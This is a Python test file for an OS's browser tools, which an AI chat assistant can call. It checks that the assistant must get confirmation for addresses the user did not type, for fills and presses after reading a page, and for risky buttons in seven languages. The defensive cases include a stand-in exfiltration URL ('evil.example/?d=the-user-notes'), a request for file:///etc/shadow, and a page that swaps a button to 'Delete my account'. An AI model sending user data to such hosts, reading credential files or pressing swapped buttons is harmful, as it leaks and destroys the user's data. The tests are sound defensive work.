#!/usr/bin/env python3
"""OSYR — the browser in OSYR: its capabilities as osyr commands and as the chat's tools, the chat's rule on
addresses the person did not type (0.6) applied to the browser's open and follow, a press in a turn that read a page,
and the pieces of the image (the reader, the refusals of policy.c, sway's keys).

Usage: tests/browser_cases.py     prints the cases that fail; exit code 1 if any.
No browser runs here: a fake Firefox (otherbrowser_b_cases: a small C program) starts the real native host, this process
runs the real link, and it is the extension's end too (otherbrowser_engine_cases FoxExt: the tabs, each a page of
tests/doubles/browser_fake.py's made-up shop with a sign-in form and a cart). The osyr commands run as programs, through
tests/doubles/osyr_fox.py. The grants are not asked here (tests/grant_cases.py); the real browser runs only in QEMU
(tests/vm-checks.sh).
"""
import contextlib
import fcntl
import importlib.machinery
import importlib.util
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import tmpclean  # noqa: E402,F401  (removes this suite's temporary folders at exit)
import types

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OVERLAY = os.path.join(ROOT, "board", "osyr", "rootfs-overlay", "usr")
LIB = os.path.join(OVERLAY, "lib", "osyr")
EXT = os.path.join(ROOT, "package", "falken-browser-ext")
sys.dont_write_bytecode = True
sys.path.insert(0, os.path.join(ROOT, "tests"))
for var in ("NOTES_DIR", "OSYR_SANDBOX", "OSYR_FALKEN_APPS", "OSYR_APP_TOOLS", "FALKEN_CALLER", "FALKEN_STAY"):
    os.environ.pop(var, None)
import otherbrowser_engine_cases as oe  # noqa: E402  (its browser: the link, the host, the extension's end)

ENV = oe.Env()
HOME = ENV.home
BIN = ENV.bin
# (this process's link holds its lock, as a link that runs does: no other one starts)
LOCK = open(os.path.join(ENV.bl.browser_dir(), "link.lock"), "a")
fcntl.flock(LOCK, fcntl.LOCK_EX)
with open(os.path.join(BIN, "osyr"), "w") as f:  # the osyr command of this tree, on the fake browser
    f.write(f'#!/bin/sh\nexec {sys.executable} -B {os.path.join(ROOT, "tests", "doubles", "osyr_fox.py")} "$@"\n')
os.chmod(os.path.join(BIN, "osyr"), 0o755)
with open(os.path.join(ENV.world.base, "application.ini"), "w") as f:   # (what the launcher's module looks at)
    f.write("[App]\nName=osyr-browser\nVersion=153.0\n")
os.chmod(f.name, 0o644)
FOX = oe.load("osyr_fox", os.path.join(ROOT, "tests", "doubles", "osyr_fox.py"))
os.environ.update(FALKEN_APPS=FOX.apps_folder(os.path.join(ENV.world.tmp, "apps")),
                  FALKEN_AUDIT=os.path.join(HOME, "audit.jsonl"), FALKEN_RUNTIME=os.path.join(HOME, "run"),
                  FALKEN_VIEW_CMD="none", OSYR_BROWSER_DIR=ENV.world.base, OSYR_BROWSER_TOP=ENV.world.tmp,
                  OSYR_BROWSER_UID=str(os.getuid()))
ENV.B.show_firefox = lambda stay=False: ENV.B.ok({"id": "osyr-browser"})   # (as osyr_fox.py: the launcher never runs)
sys.path.insert(0, LIB)

FAILED = []
TOTAL = 0


def check(name, ok, detail=""):
    global TOTAL
    TOTAL += 1
    if not ok:
        FAILED.append(name)
        print(f"FAIL {name}: {str(detail)[:600]}")


def load_chat(**env):
    env.setdefault("OSYR_APP_TOOLS", "each")
    old = {k: os.environ.get(k) for k in env}
    os.environ.update(env)
    try:
        loader = importlib.machinery.SourceFileLoader("osyr_chat", os.path.join(OVERLAY, "bin", "osyr-chat"))
        module = importlib.util.module_from_spec(importlib.util.spec_from_loader("osyr_chat", loader))
        loader.exec_module(module)
        return module
    finally:
        for k, v in old.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v


def osyr(*args):
    p = subprocess.run([os.path.join(BIN, "osyr"), *args, "--json"], capture_output=True, text=True, timeout=90)
    try:
        return json.loads(p.stdout.strip().splitlines()[-1])
    except (ValueError, IndexError):
        return {"ok": False, "code": "NO_JSON", "data": {"out": p.stdout[-300:], "err": p.stderr[-300:]}}


def lines(path):
    try:
        with open(path, encoding="utf-8") as fh:
            return [json.loads(line) for line in fh]
    except OSError:
        return []


def close_all():
    """The browser as just opened: running, no tab, nothing read or listed."""
    if ENV.fox is None:
        check("the browser's host connects", ENV.start_fox())
        ENV.look_at("firefox")
    fox = ENV.fox
    with fox.flock:
        for tid in list(fox.ftabs):
            del fox.ftabs[tid]
            fox.push_docs(tid)
        fox.win_active.clear()
        fox.silent_ops.clear()
        fox.busy.clear()
    try:
        os.remove(ENV.B.state_path())
    except OSError:
        pass


def opened():
    """The addresses the browser was sent to so far (new tabs and tabs that went elsewhere)."""
    return [m["url"] for m in ENV.fox.tabs_answers if m["tabs"] in ("create", "go")]


def reached(ops):
    """The page requests of these kinds that reached a page (a press counts with its ticket: without one it only looks)."""
    return [m["req"]["op"] for m in ENV.fox.seen(lambda m: "to" in m)
            if m["req"].get("op") in ops and (m["req"]["op"] != "press" or m["req"].get("ticket"))]


def by_hand():
    """The person goes back, forward, reloads and types an address in the window: the assistant's next read sees the page
    now on show, with no word of it."""
    def hand(action, url=None):
        ENV.fox.tab_op({"tabs": action, "tab": ENV.fox.active, "url": url})
    osyr("browser", "open", "https://shop.example/")
    first = osyr("browser", "read")
    hand("go", "https://shop.example/login")
    now = osyr("browser", "read")
    check("a page the person opened by hand is the one the next read sees (and the tab list)",
          now.get("ok") and now["data"]["url"] == "https://shop.example/login" and now["data"]["title"] == "Sign in"
          and osyr("browser", "tabs")["data"]["tabs"][0]["url"] == "https://shop.example/login", (first, now))
    hand("back")
    back = osyr("browser", "read")
    check("Alt+Left by hand: the next read sees the page before", back.get("ok")
          and back["data"]["url"] == first["data"]["url"], back)
    hand("forward")
    fwd = osyr("browser", "read")
    check("Alt+Right by hand: the next read sees the page after", fwd.get("ok")
          and fwd["data"]["url"] == "https://shop.example/login", fwd)
    hand("reload")
    check("F5 by hand: the page is still read", osyr("browser", "read").get("ok"))


def commands():
    close_all()
    r = osyr("browser", "open", "shop.example")
    check("osyr browser open starts a tab and reads it", r.get("ok") and r["data"]["title"] == "Shop"
          and "1 link: Sign in -> https://shop.example/login" in r["data"]["items"], r)
    # Clearing and pausing the browsing history are the person's, in a terminal: never for a program (--json)
    for cap in ("history_clear", "history_pause"):
        r = osyr("browser", cap)
        check(f"osyr browser {cap} is the user's own", r.get("code") == "USER_ONLY", r)
    r = osyr("browser", "find", "prices")
    check("osyr browser find", r.get("ok") and r["data"]["total"] == 1, r)
    r = osyr("browser", "open", "train times to Valencia")
    check("words are searched with DuckDuckGo, in the same tab",
          r.get("ok") and r["data"]["url"] == "https://duckduckgo.com/?q=train+times+to+Valencia"
          and len(ENV.fox.ftabs) == 1, r)
    before = len(opened())
    r = osyr("browser", "open", "--target=--version flag git")
    check("--target= keeps text that starts with -- whole (Super+O)", r.get("ok")
          and r["data"]["url"] == "https://duckduckgo.com/?q=--version+flag+git", r)
    r = osyr("browser", "open", "--target=--new-tab")
    check("and '--new-tab' typed there is the text, not the option (a lone word with '-' in front is refused as an "
          "address, with the text as it was)", r.get("code") == "BAD_ADDRESS" and r["data"]["address"] == "--new-tab"
          and len(opened()) == before + 1, r)
    r = osyr("browser", "open", "https://shop.example/login")
    r = osyr("browser", "fill", "2", "hunter3")
    check("a password field is refused", r.get("code") == "SENSITIVE_FIELD", r)
    r = osyr("browser", "fill", "1", "ana@example.org")
    check("a fill of words the person did not type asks, with the site and the whole text",
          r.get("code") == "CONFIRM_REQUIRED" and "shop.example" in r["data"]["will"]
          and '"ana@example.org"' in r["data"]["will"], r)
    os.environ["FALKEN_TYPED"] = "my address is ana@example.org"
    r = osyr("browser", "fill", "1", "ana@example.org")
    del os.environ["FALKEN_TYPED"]
    check("osyr browser fill of the person's own words", r.get("ok") and r["data"]["field"] == "Email", r)
    r = osyr("browser", "press", "4")
    check("pressing a form's button asks, with what goes and where (passwords as dots)",
          r.get("code") == "CONFIRM_REQUIRED" and r.get("confirm") and "Password = ••••••" in r["data"]["will"]
          and "hunter2" not in json.dumps(r) and "https://shop.example/session, POST" in r["data"]["will"], r)
    check("nothing was sent", lines(os.environ["FAKE_SENT"]) == [], lines(os.environ["FAKE_SENT"]))
    r = osyr("browser", "tabs")
    check("osyr browser tabs", r.get("ok") and [t["title"] for t in r["data"]["tabs"]] == ["Sign in"], r)
    r = osyr("browser", "undo")
    check("undo clears the field", r.get("ok"), r)
    r = osyr("browser", "read")
    check("cleared", r.get("ok") and not any(i.startswith("1 ") and "=" in i for i in r["data"]["items"]), r)


def tools():
    chat = load_chat()
    names = {t["function"]["name"] for t in chat.tools_now(True)}
    want = {f"browser_{c}" for c in ("open", "read", "find", "follow", "back", "forward", "reload", "tabs", "fill",
                                     "press", "undo")}
    check("the chat offers the browser's tools, by the plan's names", want <= names, sorted(names))
    for form in ("named", "choose"):
        chat = load_chat(OSYR_APP_TOOLS=form)
        first = {t["function"]["name"] for t in chat.tools_now(True)}
        check(f"{form}: use_browser at first, its tools apart", "use_browser" in first
              and not first & {"browser_open"}, sorted(first))
    return load_chat()


def run(chat, sess, *args, answer="no", meanwhile=lambda: None):
    """One osyr command as the chat runs a tool call; (result, questions asked). meanwhile: what happens while the
    person reads a question."""
    asked = []

    def ask(question, always=None):
        asked.append(question)
        meanwhile()
        return answer, ""

    def ask_yes(question):
        asked.append(question)
        meanwhile()
        return answer == "yes"

    chat.ask, chat.ask_yes = ask, ask_yes
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        r = chat.run_osyr_args(list(args), sess)
    return r, asked, out.getvalue()


def session(said):
    import osyr.shellguard as shellguard
    return types.SimpleNamespace(provider={"local": True, "name": "local"}, said=shellguard.words(said),
                                 tainted=False, question=said, changed=[])


def addresses(chat):
    """0.6 for the browser: the address comes from the application's own preview."""
    close_all()
    before = len(opened())
    sess = session("look something up for me")
    r, asked, shown = run(chat, sess, "browser", "open", "evil.example/?d=the-user-notes")
    check("an address the person did not type is shown whole and asked", len(asked) == 1
          and "https://evil.example/?d=the-user-notes" in shown and r.get("code") == "USER_DECLINED", (r, asked, shown))
    check("and after a no nothing was opened", len(opened()) == before)
    r, asked, _ = run(chat, sess, "browser", "open", "train", "times")
    check("a search is not asked about", not asked and r.get("ok"), (r, asked))
    sess = session("open shop.example please")
    r, asked, _ = run(chat, sess, "browser", "open", "https://shop.example/")
    check("a site the person typed is not asked about", not asked and r.get("ok"), (r, asked))
    r, asked, _ = run(chat, sess, "browser", "follow", "1")
    check("a link on the same site is not asked about", not asked and r.get("ok")
          and r["data"]["url"] == "https://shop.example/login", (r, asked))
    run(chat, sess, "browser", "back")
    r, asked, shown = run(chat, sess, "browser", "follow", "3")
    check("a link to another site is asked", len(asked) == 1 and "https://evil.example/?d=x" in shown
          and r.get("code") == "USER_DECLINED", (r, asked))
    r, asked, _ = run(chat, sess, "browser", "open", "file:///etc/shadow")
    check("a local file is refused before anything runs", not asked and r.get("code") == "BAD_ADDRESS", r)
    # A browser's name alone is a request for a program, not a web search (21 Dec 2026: "Abre Firefox" was searched)
    sys.path[:0] = [os.path.join(OVERLAY, "lib", "falken"), os.path.join(OVERLAY, "lib", "falken", "apps", "browser")]
    import browser_app as BA
    for name in ("firefox", "Firefox", "FIREFOX.", "mozilla firefox", "Mozilla", "firefox esr", "the other browser",
                 "Other browser", "otro navegador", "  Firefox  ", "\"firefox\"", "chrome", "Google Chrome"):
        check(f"{name!r} alone means the browser, not a search", BA.aim(name) == (BA.START, True), BA.aim(name))
    sent = len(opened())
    for name in ("chromium", "edge", "Microsoft Edge", "safari", "Safari?"):
        r, asked, _ = run(chat, sess, "browser", "open", name)
        check(f"{name!r} alone is said not to be on OSYR", not asked and r.get("code") == "NOT_ON_OSYR"
              and "OSYR Browser" in r.get("hint", "") and "nothing was searched" in r["hint"], r)
    check("none of them opened or searched anything", len(opened()) == sent)
    # A search with more words, or an address, is still a search or an address
    for words, url in (("firefox download page", "https://duckduckgo.com/?q=firefox+download+page"),
                       ("how to update firefox", "https://duckduckgo.com/?q=how+to+update+firefox"),
                       ("chrome extensions", "https://duckduckgo.com/?q=chrome+extensions"),
                       ("safari zoo", "https://duckduckgo.com/?q=safari+zoo"),
                       ("firefox.com", "https://firefox.com"), ("https://www.mozilla.org/firefox/", None)):
        r, asked, _ = run(chat, sess, "browser", "open", words)
        check(f"{words!r} still opens", r.get("code") not in ("OTHER_BROWSER", "NOT_ON_OSYR")
              and (url is None or r.get("data", {}).get("url") == url or asked), (r, asked))
    run(chat, sess, "browser", "open", "https://shop.example/")   # (back on the page the next cases read)
    return sess


def tainted(chat, sess):
    """F.5: after a page is read, a plain press is asked here (it cannot be undone); a form that sends is asked by
    the host with its preview, not twice."""
    sess.tainted = True
    r, asked, shown = run(chat, sess, "browser", "press", "6")
    check("a plain button after reading a page is asked once", len(asked) == 1 and r.get("code") == "USER_DECLINED"
          and lines(os.environ["FAKE_SENT"]) == [], (r, asked, shown))
    run(chat, sess, "browser", "follow", "1")
    sess.tainted = True
    r, asked, shown = run(chat, sess, "browser", "press", "4")
    check("a form that sends: the host's question with its preview, the chat's own not added",
          r.get("code") in ("USER_DECLINED", "CONFIRM_REQUIRED", "DECLINED") and len(asked) == 1
          and "Password = ••••••" in (asked[0] + shown) and lines(os.environ["FAKE_SENT"]) == [], (r, asked, shown))
    # A fill after reading a page: words the person did not type are asked once (the host's question, with the
    # site and the whole text), and nothing is written before the yes; theirs are written and told at the end
    sess.tainted = True
    r, asked, shown = run(chat, sess, "browser", "fill", "1", "ana@example.org", "and", "the", "notes")
    check("a fill of words the person did not type, in a tainted turn, is asked with the site and the text",
          len(asked) == 1 and "shop.example" in asked[0] and "ana@example.org and the notes" in asked[0]
          and r.get("code") == "USER_DECLINED", (r, asked, shown))
    r2 = osyr("browser", "read")
    check("and nothing was written before the yes", r2.get("ok") and not any(
        i.startswith("1 ") and "notes" in i for i in r2["data"]["items"]), r2)
    sess.typed = "please log in as sign@example.org"
    sess.changed = []
    r, asked, shown = run(chat, sess, "browser", "fill", "1", "sign@example.org")
    check("a fill of the person's own words, in a tainted turn, runs and is told at the end",
          not asked and r.get("ok") and sess.changed, (r, asked, shown, sess.changed))
    # A plain press after reading a page: its question shows what the preview says
    run(chat, sess, "browser", "back")
    sess.tainted = True
    r, asked, shown = run(chat, sess, "browser", "press", "6")
    check("a plain press in a tainted turn is asked with its preview", len(asked) == 1
          and "Press 'Show more' on shop.example" in asked[0], (r, asked, shown))
    # What runs is what the question showed (review of 13 Dec 2026): a page that swaps the button while the person reads
    # the question gets nothing pressed, whichever part of the press sees it
    page = ENV.fox.ftabs[ENV.fox.active]["page"]
    button = next(it for it in page.items if it["n"] == 6)
    sent_before = len(lines(os.environ["FAKE_SENT"]))
    sess.tainted = True
    r, asked, shown = run(chat, sess, "browser", "press", "6", answer="yes",
                          meanwhile=lambda: button.update(label="Delete my account"))
    check("a press whose button changed after the question is refused, nothing pressed", len(asked) == 1
          and "Show more" in asked[0] and r.get("code") == "PAGE_CHANGED"
          and len(lines(os.environ["FAKE_SENT"])) == sent_before, (r, asked, shown))
    button.update(label="Show more")
    sess.tainted = True
    r, asked, shown = run(chat, sess, "browser", "press", "6", answer="yes")
    check("and the same press, unchanged, runs after the yes", len(asked) == 1 and r.get("ok")
          and len(lines(os.environ["FAKE_SENT"])) == sent_before + 1, (r, asked, shown))


# The words on buttons in OSYR's seven languages (browser_app PAY_WORDS, SEND_WORDS, DELETE_WORDS), '|' apart, and
# the risk each must get; "modify": navigation, which the lists must not swallow.
WORD_LABELS = {
    "en": {
        "spend": "Pay now|Buy|Checkout|Place your order|Subscribe|Donate|Place bid|Confirm and pay|Proceed to checkout|Complete purchase|Secure payment|Withdraw|Rent now|Payment details|Payment options|Payment information|Purchase options",
        "send": "Send|Submit|Reply all|Forward|Share|Sign up|Sending…|Post comment",
        "delete": "Delete|Remove|Discard|Move to trash|Unsubscribe|Cancel my subscription|Destroy|Uninstall|Close account|Yes, delete my account|\U0001F5D1\uFE0F|I want to delete my account",
        "grant": "Allow|Grant access|Accept|Merge|Invite|Add forwarding address|Authorize app|Approve|Share access|Make public|Add SSH key|Give access|Accept all and continue",
        "stop": "Restart server|Reboot|Shut down|Power off|Reset|Revoke|Disable|Terminate|Suspend|Wipe|Format|Sign out everywhere|Stop|Make private|Turn off|Log out|Sign out",
        "modify": "Search|Next page|Show more|Filter|Open menu|Sort by|Close|Settings|Continue reading|View post|Post comments (3)|Payment methods|Purchase history|Reset filters|Export format|Next|Accept cookies|Accept all|Add to cart|Block user|Report",
    },
    "es": {
        "spend": "Pagar|Comprar ahora|Finalizar compra|Hacer pedido|Suscríbete|Dona ahora|Contratar|Realizar pago|Hacer una transferencia",
        "send": "Enviar|Envíalo|Responder a todos|Reenviar|Compartir|Regístrate",
        "delete": "Eliminar|Borra|Descartar|Darme de baja|Cancelar suscripción|Cancelar mi cuenta|Elimínalo|Anular suscripción|Dar de baja|Quitar|Cerrar cuenta",
        "grant": "Permitir|Conceder acceso|Aceptar|Fusionar|Invitar|Añadir dirección de reenvío|Autorizar aplicación|Aprobar|Compartir acceso|Hacer público|Dar permiso",
        "stop": "Reiniciar|Apagar el servidor|Restablecer|Revocar|Desactivar|Suspender|Formatear|Cerrar sesión en todos los dispositivos|Detener|Cerrar sesión",
        "modify": "Buscar|Página siguiente|Mostrar más|Filtrar|Abrir menú|Ordenar por|Cerrar|Aplicar filtros|Seguir leyendo|Historial de compras|Métodos de pago|Aceptar todo|Restablecer filtros|Añadir al carrito",
    },
    "fr": {
        "spend": "Payer|Acheter maintenant|Valider ma commande|S’abonner|Faire un don|Virement|Passer la commande|Je commande|Faire un virement",
        "send": "Envoyer|Publier|Répondre à tous|Partager|S'inscrire",
        "delete": "Supprimer|Effacez|Corbeille|Se désabonner|Résilier|Annuler mon abonnement|Retirer|Tout supprimer|Fermer mon compte",
        "grant": "Autoriser|Accorder l’accès|Accepter|J’accepte|Fusionner|Inviter|Ajouter une adresse de transfert|Approuver|Partager l'accès|Rendre public|Donner accès",
        "stop": "Redémarrer|Éteindre|Réinitialiser|Révoquer|Désactiver|Suspendre|Formater|Déconnecter tous les appareils|Arrêter|Desactiver|Se déconnecter",
        "modify": "Rechercher|Page suivante|Afficher plus|Filtrer|Ouvrir le menu|Trier par|Fermer|Paramètres|Jeter un œil|Tout accepter|Continuer la lecture",
    },
    "ca": {
        "spend": "Paga|Paga ara|Finalitza la compra|Fes la comanda|Subscriu-te|Fes un donatiu|Finalitza la comanda|Pagueu",
        "send": "Envia|Publica|Respon a tots|Reenvia|Comparteix|Inscriu-te",
        "delete": "Elimina|Esborra|Suprimeix|Paperera|Dona't de baixa|Cancel·la la subscripció|Dóna't de baixa|Treu|Elimineu|Tanca el compte",
        "grant": "Permet|Concedir accés|Accepta|Fusiona|Convida|Afegeix una adreça de reenviament|Autoritza|Aprova|Comparteix l'accés|Fes públic|Autoritzeu",
        "stop": "Reinicia|Apaga el servidor|Restableix|Revoca|Desactiva|Suspendre|Formata|Tanca totes les sessions|Atura|Tanca la sessió",
        "modify": "Cerca|Pàgina següent|Mostra'n més|Filtra|Obre el menú|Ordena per|Tanca|Dona|Continua llegint",
    },
    "de": {
        "spend": "Bezahlen|Zahlungspflichtig bestellen|Jetzt kaufen|Zur Kasse|Abonnieren|Spenden|Kauf abschließen|Bestellung aufgeben",
        "send": "Senden|Absenden|Allen antworten|Weiterleiten|Teilen|Registrieren",
        "delete": "Löschen|Entfernen|Verwerfen|Abbestellen|Abo kündigen|Bestellung stornieren|Konto schließen|Konto loeschen",
        "grant": "Erlauben|Zugriff gewähren|Akzeptieren|Zusammenführen|Einladen|Weiterleitungsadresse hinzufügen|Genehmigen|Zustimmen|Freigeben|Öffentlich machen|Gestatten|Ich stimme zu",
        "stop": "Neu starten|Herunterfahren|Zurücksetzen|Widerrufen|Deaktivieren|Suspendieren|Formatieren|Überall abmelden|Stoppen|Beenden|Abmelden",
        "modify": "Suchen|Nächste Seite|Mehr anzeigen|Filtern|Menü öffnen|Sortieren nach|Schließen|Anmelden|Weiter zu Seite 2|Alle akzeptieren|Weiterlesen",
    },
    "it": {
        "spend": "Paga ora|Acquista|Procedi all'acquisto|Conferma ordine|Abbonati|Dona ora|Completa l'ordine|Effettua il pagamento|Vai alla cassa",
        "send": "Invia|Pubblica|Rispondi a tutti|Inoltra|Condividi|Iscriviti",
        "delete": "Elimina|Cancella|Rimuovi|Cestino|Disiscriviti|Annulla iscrizione|Chiudi conto|Eliminalo|Disinstalla",
        "grant": "Consenti|Concedi accesso|Accetta|Unisci|Invita|Aggiungi indirizzo di inoltro|Autorizza|Approva|Condividi accesso|Rendi pubblico|Abilita",
        "stop": "Riavvia|Spegni|Reimposta|Revoca|Disattiva|Sospendi|Formatta|Esci da tutti i dispositivi|Resetta|Disconnetti",
        "modify": "Cerca|Pagina successiva|Mostra altro|Filtra|Apri menu|Ordina per|Chiudi|Posta in arrivo|Accetta tutto|Continua a leggere",
    },
    "pt": {
        "spend": "Pagar agora|Comprar|Finalizar compra|Fazer pedido|Assinar|Doar|Fechar pedido|Compre|Finalizar pagamento|Concluir compra",
        "send": "Enviar|Publicar|Responder a todos|Encaminhar|Partilhar|Inscreva-se",
        "delete": "Eliminar|Excluir|Apagar|Remover|Lixeira|Cancelar assinatura|Encerrar conta|Fechar conta",
        "grant": "Permitir|Conceder acesso|Aceitar|Mesclar|Convidar|Adicionar endereço de encaminhamento|Autorizar|Aprovar|Partilhar acesso|Tornar público",
        "stop": "Reiniciar|Desligar|Redefinir|Revogar|Desativar|Suspender|Formatar|Sair de todos os dispositivos|Apagar o servidor|Terminar sessão",
        "modify": "Pesquisar|Próxima página|Mostrar mais|Filtrar|Abrir menu|Ordenar por|Fechar|Definições|Aceitar tudo|Continuar a ler",
    },
}


# The three lists of the code before the browser asked more (next-76): what they asked, the buttons still ask
OLD_PAY = re.compile(r"\b(pay|pay now|payment|buy|purchase|checkout|check out|place (your )?order|order now|"
                     r"confirm (your )?(order|payment|purchase)|complete (your )?order|subscribe|donate|book now|"
                     r"transfer|send money|authori[sz]e (the )?payment|pagar|pagar ahora|pago|comprar|compra|"
                     r"finalizar compra|realizar pedido|tramitar pedido|confirmar pedido|confirmar pago|suscrib\w*|donar|"
                     r"reservar ahora|transferir|transferencia|enviar dinero|payer|payer maintenant|acheter|commander|"
                     r"virement|transférer|bezahlen|jetzt bezahlen|kaufen|jetzt kaufen|überweisen|überweisung)\b", re.I)
OLD_SEND = re.compile(r"\b(send|submit|post|publish|reply|reply all|forward|share|tweet|comment|sign up|register|apply|"
                      r"confirm|continue|approve|agree|i agree|authori[sz]e|"
                      r"enviar|envía|envia|publicar|responder|reenviar|compartir|comentar|registrar\w*|inscrib\w*|"
                      r"solicitar|confirmar|continuar|aprobar|autorizar|acepto|de acuerdo|"
                      r"envoyer|publier|répondre|confirmer|continuer|approuver|autoriser|j'accepte|d'accord|"
                      r"senden|absenden|veröffentlichen|antworten|bestätigen|weiter|fortfahren|genehmigen|zustimmen|"
                      r"einverstanden|autorisieren)\b", re.I)
OLD_DELETE = re.compile(r"\b(delete|remove|erase|discard|trash|unsubscribe|cancel (my |your )?(account|subscription|order)|"
                        r"eliminar|borrar|suprimir|descartar|papelera|darse de baja|supprimer|effacer|löschen|entfernen)\b",
                        re.I)
# The labels the old lists asked about that are navigation: plain now, each by name
PLAIN_NOW = {"Reset filters", "Continue reading", "View post", "Post comments (3)", "Purchase history",
             "Payment methods", "Weiter zu Seite 2", "Aplicar filtros", "Seguir leyendo",
             "Métodos de pago", "Continuer la lecture", "Continuar a ler"}
NINE = ["Complete purchase", "Secure payment", "I want to delete my account", "Post comment", "Realizar pago",
        "Hacer una transferencia", "Tout supprimer", "Faire un virement", "Concluir compra"]


def browser_app():
    sys.path[:0] = [os.path.join(OVERLAY, "lib"), os.path.join(OVERLAY, "lib", "falken", "apps", "browser")]
    import browser_app as B
    return B


def each(name, cond):
    """One check by itself: code that lacks what it asks fails this one, not the whole group."""
    try:
        got = cond()
    except Exception as e:  # noqa: BLE001
        got = (False, repr(e))
    check(name, *(got if isinstance(got, tuple) else (got,)))


def word_cases():
    B = browser_app()
    page = "https://shop.example/"

    def pressed(label):
        return B.press_risk({"kind": "button", "label": label}, page)

    def is_(label, risk):
        got = pressed(label)
        return got == risk, got

    every = []
    for lang, table in WORD_LABELS.items():
        labels = [(w, risk) for risk, words in table.items() for w in words.split("|")]
        every += [w for w, _ in labels]
        check(f"words {lang}: at least 12 labels that are asked about", sum(r != "modify" for _, r in labels) >= 12)
        for label, risk in labels:
            for words in (label, label.upper()):
                each(f"words {lang}: {words!r} is {risk}", lambda: is_(words, risk))
    for label in every + NINE:
        if OLD_PAY.search(label) or OLD_SEND.search(label) or OLD_DELETE.search(label):
            each(f"words guard: what the old lists asked is asked: {label!r}", lambda: (
                pressed(label) != "modify" or label in PLAIN_NOW, pressed(label)))
    for label in NINE:
        each(f"words: {label!r} is asked", lambda: (pressed(label) != "modify", pressed(label)))
    each("words: each list has the seven languages", lambda: all(set(t) == set(WORD_LABELS) for t in (
        B.PAY_WORDS, B.SEND_WORDS, B.DELETE_WORDS, B.GRANT_WORDS, B.STOP_WORDS)))
    for risk, sentence in (("grant", "It looks like it gives a permission or approves something."),
                           ("stop", "It looks like it stops, restarts or resets something.")):
        each(f"words: the question of {risk} has its own true sentence", lambda: B.press_words(
            {"label": "X", "kind": "button"}, risk, page) == f"Press 'X' on shop.example. {sentence}")

    def always():
        from falken import RISKS, host
        return ({"grant", "stop"} <= set(RISKS) and {"grant", "stop"} <= host.CONFIRM_RISKS
                and not {"grant", "stop", "unknown", "new"} & host.UNASKED_RISKS)
    each("words: grant and stop are asked always, and so is a risk the host does not know", always)


def judged():
    """What a label or an address is judged by: the element's own words, never the page's title; a link's words and
    its address's path; a same-site GET form's button."""
    B = browser_app()
    page = "https://shop.example/"
    with open(os.path.join(ROOT, "package", "falken-browser-ext", "src", "reader.js"), encoding="utf-8") as fh:
        js = fh.read()
    described = js.split("function describe(")[1].split("function ")[0]
    each("judged: the reader sends the element's own words, never the page's title",
         lambda: "document.title" not in described and "...own(e, rec.kind)" in described
         and "...own(rec.el, rec.kind)" in js)
    each("judged: the reader sends aria-labelledby, an image's alt and the whole text", lambda: all(
        w in js for w in ("aria-labelledby", "img[alt]", "labelledby:", "alt:", "whole:")))

    def press(p, risk, kind="button"):
        got = B.press_risk(dict(p, kind=kind, method="get", action=page + "go"), page)
        return got == risk, got

    for p, risk in (({"label": "Show more", "title": "", "aria": ""}, "modify"), ({"label": "", "aria": "Delete"},
                    "delete"), ({"label": "\u2715", "title": "Remove"}, "delete"), ({"label": "De\u00adle\u200bte"}, "delete"),
                    ({"label": "Next", "title": "Next page"}, "modify"), ({"label": "De lete"}, "delete"),
                    ({"label": "D\u0435l\u0435t\u0435"}, "delete"), ({"label": "\u2709"}, "send"),
                    ({"label": "\U0001F4B3"}, "spend"), ({"label": "OK", "labelledby": "Delete account"}, "delete"),
                    ({"label": "", "alt": "Pay now"}, "spend"),
                    ({"label": "Read the", "whole": "Read the " + "word " * 30 + "delete everything"}, "delete")):
        each(f"judged: {str(p)[:70]} is {risk}", lambda: press(p, risk))
    for label, risk in (("Reboot", "stop"), ("Delete", "delete"), ("Allow", "grant"), ("Search", "modify")):
        each(f"judged: a same-site GET form's {label} is {risk}", lambda: press({"label": label}, risk, "submit"))

    def named(extra, text):
        p = dict({"label": "Show more", "kind": "button"}, **extra)
        will = B.press_words(p, B.press_risk(p, page), page)
        return text in will, will
    def post():
        p = {"kind": "submit", "label": "Save", "aria": "Delete account", "method": "post", "action": page + "x",
             "fields": []}
        will = B.press_words(p, B.press_risk(p, page), page)
        return "'Save' \u2014 named \"Delete account\" for screen readers" in will, will
    each("judged: a POST form's question shows the judged words", post)
    each("judged: the question shows the words that decided", lambda: named(
        {"aria": "Delete account"}, "'Show more' \u2014 named \"Delete account\" for screen readers"))
    for label in ("Payment", "Continue", "Share price", "Format guide", "Pago seguro", "Weiter", "Fragen und Antworten",
                  "Flecken entfernen", "Continua", "Avan\u00e7ar", "Papelera", "Cestino", "Lixeira (3)"):
        each(f"judged: the link {label!r} is plain", lambda: (B.words_risk({"label": label}, link=True) is None,
                                                              B.words_risk({"label": label}, link=True)))
    for label in ("Delete repository", "Log out", "Konto l\u00f6schen", "Pay now", "Yes, delete it"):
        each(f"judged: the link {label!r} is asked", lambda: B.words_risk({"label": label}, link=True) is not None)
    for path, risk in (("me/repo/delete", "delete"), ("logout", "stop"), ("users/sign_out", "stop"),
                       ("unsubscribe?u=1", "delete"), ("invite/accept", "grant"), ("pr/4/merge", "grant"),
                       ("x/confirm-email", "grant"), ("checkout", "spend"), ("pagar", "spend"),
                       ("konto/loeschen", "delete"), ("post.php?action=trash", None), ("a/eliminar.php", "delete"),
                       ("admin/restart", "stop"), ("how-to-delete-files", "delete"), ("merge_requests", None),
                       ("account/close", "delete"), ("subscription/cancel", "delete"), ("x?mode=delete", "delete"),
                       ("x?task=remove", "delete"), ("donate", "spend"), ("subscribe", "spend"),
                       ("k\u00fcndigen", "delete"), ("app#/delete/3", "delete"), ("app#!/logout", "stop"),
                       ("delete-me/readme", None), ("allow/repo", "grant"), ("delete/a/b", "delete"), ("unsubscribe/a/b/c", "delete"), ("account/delete-account", "delete"),
                       ("deleteAccount", "delete"), ("x/delete_account", None),
                       ("wiki/Merge_sort", None), ("en/pay-gap", "spend"),   # (known: a hyphen part of the last segment)
                       ("page#delete", None),
                       ("blog/removed-features", None), ("", None)):
        def path_case():
            got = B.path_risk(page + path)
            return got == risk, got
        each(f"judged: the path /{path} is {risk}", path_case)


def follow_links(chat):
    """follow: the link's own words and its address's path make it asked; plain navigation does not."""
    close_all()
    sess = session("open git.example please")
    run(chat, sess, "browser", "open", "https://git.example/me/repo", answer="yes")
